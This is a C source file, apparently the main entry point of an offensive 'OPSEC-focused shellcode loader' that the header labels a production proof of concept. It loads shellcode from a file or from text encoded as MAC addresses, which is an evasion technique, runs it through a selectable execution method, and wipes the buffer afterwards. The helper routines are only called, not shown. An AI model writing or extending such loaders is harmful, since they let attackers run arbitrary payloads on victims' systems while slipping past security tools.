/*
 * main.c - Entry point
 *
 * OPSEC-Focused Shellcode Loader
 * Full Production PoC
 */

#include "../include/loader.h"
#include "../include/file_ops.h"
#include "../include/execution.h"
#include "../include/utils.h"

int main(int argc, char* argv[]) {
    LOADER_CONFIG config = {0};
    SHELLCODE_CONTEXT shellcodeCtx = {0};
    LOADER_ERROR result;

    // Print banner
    PrintBanner();

    // Parse command line arguments
    result = ParseCommandLine(argc, argv, &config);
    if (result != LOADER_SUCCESS) {
        PrintUsage(argv[0]);
        return result;
    }

    if (config.verbose) {
        PrintConfig(&config);
    }

    // ===============================================================
    // STAGE 1: PAYLOAD LOADING/STAGING
    // ===============================================================
    printf("\n");
    PrintInfo("===============================================================");
    PrintInfo(" STAGE 1: PAYLOAD LOADING/STAGING");
    PrintInfo("===============================================================");
    printf("\n");

    if (config.use_mac) {
        // Load from MAC addresses file
        result = ReadShellcodeFromMACFile(config.filename, &shellcodeCtx);
        if (result != LOADER_SUCCESS) {
            printf("[-] Failed to load shellcode from MAC file: %s\n", GetErrorString(result));
            return result;
        }
    } else {
        // Load from file
        result = ReadShellcodeFromFile(config.filename, &shellcodeCtx);
        if (result != LOADER_SUCCESS) {
            printf("[-] Failed to load shellcode: %s\n", GetErrorString(result));
            return result;
        }
    }

    PrintSuccess("Shellcode loaded successfully");
    printf("[+] Size: %zu bytes\n", shellcodeCtx.size);

    if (config.verbose) {
        DisplayShellcodeInfo(shellcodeCtx.buffer, shellcodeCtx.size);
    }

    // ===============================================================
    // STAGE 2: EXECUTE SHELLCODE
    // ===============================================================
    printf("\n");
    PrintInfo("===============================================================");
    PrintInfo(" STAGE 2: EXECUTION");
    PrintInfo("===============================================================");
    printf("\n");
    
    printf("[*] Execution method: %s\n", GetMethodName(config.method));
    
    if (config.pause_before_exec) {
        PrintWarning("Press ENTER to execute shellcode (CTRL+C to abort)...");
        getchar();
    }
    
    result = ExecuteShellcode(&shellcodeCtx, config.method);
    if (result != LOADER_SUCCESS) {
        printf("[-] Execution failed: %s\n", GetErrorString(result));
        goto cleanup;
    }
    
    PrintSuccess("Execution completed");
    
    // ===============================================================
    // STAGE 3: CLEANUP
    // ===============================================================
cleanup:
    printf("\n");
    PrintInfo("===============================================================");
    PrintInfo(" STAGE 3: CLEANUP");
    PrintInfo("===============================================================");
    printf("\n");
    
    if (config.cleanup_on_exit && shellcodeCtx.buffer) {
        SecureZeroMemory(shellcodeCtx.buffer, shellcodeCtx.size);
        free(shellcodeCtx.buffer);
        PrintSuccess("Shellcode buffer zeroed and freed");
    }
    
    if (shellcodeCtx.execMemory) {
        CleanupExecutableMemory(shellcodeCtx.execMemory, shellcodeCtx.size);
    }
    
    printf("\n[*] Loader exiting with code: %d\n", result);
    return result;
}